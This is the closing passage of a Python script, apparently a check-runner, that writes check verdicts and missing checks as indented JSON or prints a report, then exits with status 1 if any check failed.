                          "rows": [{"verdict": v, "check": c, "detail": d} for v, c, d in res.rows],
                          "checks_missing": res.missing()}, indent=2))
    else:
        res.report()
    return 1 if res.failed else 0


if __name__ == "__main__":
    sys.exit(main())
